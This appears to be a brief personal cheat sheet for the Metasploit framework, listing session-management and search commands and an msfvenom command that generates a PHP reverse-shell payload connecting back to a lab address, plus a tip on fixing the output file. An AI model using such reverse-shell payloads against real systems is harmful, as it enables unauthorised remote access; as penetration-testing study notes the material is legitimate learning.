"msfconsole" to open metasploit framework
"backgound" or CTRL + Z can be use to background a session.
"sessions" command to view all sessions
"sessions -i number" to switch to that session
"search" to search for exploit
"info" to view all detailed info

msfvenow is used to generate payloads which be directly sent to the target

```
msfvenom -p php/reverse_php LHOST=10.0.2.19 LPORT=7777 -f raw > reverse_shell.php
```

this will generate a php payload
Please note: The output PHP file will miss the starting PHP tag commented and the end tag (`?>`)
The reverse_shell.php file should be edited to convert it into a working PHP file.